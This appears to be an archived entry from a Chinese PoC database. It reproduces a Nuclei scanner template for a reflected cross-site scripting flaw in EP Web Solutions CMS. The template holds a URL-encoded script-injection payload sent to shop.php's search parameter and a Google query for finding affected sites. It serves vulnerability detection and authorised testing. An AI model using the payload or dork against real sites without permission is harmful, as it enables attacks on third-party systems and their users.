---
title: 'ep-web-cms-xss: EP Web Solutions CMS - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: EP Web Solutions CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ep-web-cms-xss.yaml
biupoc_url: https://poc.biu.life/ti/IFPFZnbXjCfhh1_9p8UcU7yG8jkZ7JHdyyuHoZk9_eQ6soovDnaLQGe6jnSXKtPBbOWwis18UG_YIMeBP4IdKaj_uBPovzseeTHr-3vvPAPgicw
references:
- https://cxsecurity.com/issue/WLB-2020090139
- https://cxsecurity.com/author/Mostafa+Farzaneh/1/
- https://www.scribd.com/document/750003702/nykaa
---

# ep-web-cms-xss: EP Web Solutions CMS - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IFPFZnbXjCfhh1_9p8UcU7yG8jkZ7JHdyyuHoZk9_eQ6soovDnaLQGe6jnSXKtPBbOWwis18UG_YIMeBP4IdKaj_uBPovzseeTHr-3vvPAPgicw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：EP Web Solutions CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cross-site scripting is an attack in which an attacker injects malicious executable scripts into the code of a trusted application or website.

## PoC

```yaml
id: ep-web-cms-xss

info:
  name: EP Web Solutions CMS - Cross Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Cross-site scripting is an attack in which an attacker injects malicious executable scripts into the code of a trusted application or website.
  reference:
    - https://www.exploitalert.com/view-details.html?id=36197
    - https://cxsecurity.com/ascii/WLB-2020090139
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
    google-query: intext:"EPweb " || intext:" Evergreen Park Web"
  tags: xss,epweb,unauth,cms,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/shop.php?search=%22/%3E%3Cscript%3Ealert(document.domain)%3C/script%3E"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "/><script>alert(document.domain)</script>") && contains(body, "EPweb")'
        condition: and
# digest: 4a0a00473045022100e44a139e6d914434a3c25997f599aa842a2dd1ec2ff3caf83a04c7f31835c7bd0220142c53d620fa5517fa131dbb6e6474168b4b046680a0c6cc6cf90c58a5df2c45:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ep-web-cms-xss-ep-web-solutions-cms-cross-site-scripting.yaml`](../../pocs/2025/2025_ep-web-cms-xss-ep-web-solutions-cms-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ep-web-cms-xss.yaml
- https://cxsecurity.com/issue/WLB-2020090139
- https://cxsecurity.com/author/Mostafa+Farzaneh/1/
- https://www.scribd.com/document/750003702/nykaa
